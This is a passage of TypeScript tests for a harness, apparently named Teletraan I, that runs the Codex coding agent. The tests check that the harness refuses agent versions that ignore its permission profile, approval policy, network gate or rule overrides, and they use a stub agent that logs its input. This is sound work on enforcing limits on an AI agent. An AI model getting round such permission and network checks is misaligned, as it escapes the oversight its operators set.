    const { home } = setup(t);
    const known = {
      "account/read": { account: {}, requiresOpenaiAuth: true },
      "config/read": { config: {} },
      "thread/start": { thread: { id: "1" }, approvalsReviewer: "user", activePermissionProfile: { id: "teletraan" } },
      "turn/start": { turn: { id: "1" } },
      ...answers,
    };
    putFiles(home, {
      "tools/codex/bin/codex.js": `const known = ${JSON.stringify(known)};
require("readline").createInterface({ input: process.stdin }).on("line", (line) => {
  const { id, method, params } = JSON.parse(line);
  require("fs").appendFileSync("told.txt", line + "\\n");
  const unread = ${JSON.stringify(unread ?? "")};
  if (method === "thread/start" && unread) console.log(JSON.stringify({ method: "configWarning", params: { summary: "Error parsing rules; custom rules not applied.", path: require("path").resolve(unread) } }));
  if (id) console.log(JSON.stringify({ id, result: { ...(method === "thread/start" && { approvalPolicy: params.approvalPolicy }), ...known[method] } }));
  if (method === "turn/start") console.log(JSON.stringify({ method: "turn/completed", params: { threadId: "1", turn: { status: "completed" } } }));
});`,
    });
    const { run, events, repo } = startIn(t, join(home, "tools", "codex", "bin", "codex.js"), files);
    const told = (): { method: string; params?: any }[] => readFileSync(join(repo, "told.txt"), "utf8").trim().split("\n").map((line) => JSON.parse(line));
    return { run, events, told };
  };
  const feature = (enabled: boolean) => ({ data: [{ name: "network_proxy", enabled }], nextCursor: null });

  test("signed out, it fails straight away and says how to sign in", { timeout: 60_000 }, async (t) => {
    const { run, events } = startIn(t, codexProgram());
    assert.equal(await run.done, "failed");
    assert.match(JSON.stringify(events), /type: \/login codex/);
  });

  for (const [what, answers] of Object.entries({
    "a version that ignores our limits": { "thread/start": { thread: { id: "1" }, approvalsReviewer: "user", activePermissionProfile: null } },
    "a version that ignores when to ask": { "thread/start": { thread: { id: "1" }, approvalPolicy: "never", approvalsReviewer: "user", activePermissionProfile: { id: "teletraan" } } },
    // Then the network would be open.
    "a version that can't switch its gate on": { "experimentalFeature/list": feature(false) },
  })) {
    test(`${what} gets no work`, { timeout: 60_000 }, async (t) => {
      const { run, events, told } = startStandIn(t, answers);
      assert.equal(await run.done, "failed");
      assert.match(JSON.stringify(events), /did not accept Teletraan I's safety limits/);
      assert.ok(!told().some(({ method }) => method === "turn/start"));
    });
  }

  const own = { ".codex/rules/default.rules": 'prefix_rule(pattern=["tar"], decision="allow")\n' };
  for (const [what, files, unread, outcome] of [
    ["a version that goes by the person's own rules gets no work", own, undefined, "failed"],
    ["a version that only can't read the rules of the repo gets no work either", own, ".codex/rules/planted.rules", "failed"],
    ["a version that puts the person's own rules aside gets to work", own, "../.codex/rules/teletraan.rules", "completed"],
    ["without rules, a version may say nothing about them", {}, undefined, "completed"],
  ] as const) {
    test(what, { timeout: 60_000 }, async (t) => {
      const { run, events, told } = startStandIn(t, { "experimentalFeature/list": feature(true) }, files, unread);
      assert.equal(await run.done, outcome, JSON.stringify(events));
      assert.equal(/Codex has rules of its own on this computer/.test(JSON.stringify(events)), outcome === "failed");
      assert.equal(told().some(({ method }) => method === "turn/start"), outcome === "completed");
    });
  }

  for (const [what, answer, isOpen] of [["with a gate gets its packages", feature(true), true], ["without a gate gets no network", { data: [], nextCursor: null }, false]] as const) {
    test(`a version ${what}`, { timeout: 60_000 }, async (t) => {
      const { run, told, events } = startStandIn(t, { "experimentalFeature/list": answer });
      assert.equal(await run.done, "completed", JSON.stringify(events));
      const { network } = told().find(({ method }) => method === "thread/start")!.params.config.permissions.teletraan;
      assert.equal(network.enabled, isOpen);
      if (isOpen) assert.equal(network.mode, "limited");
    });
  }
});
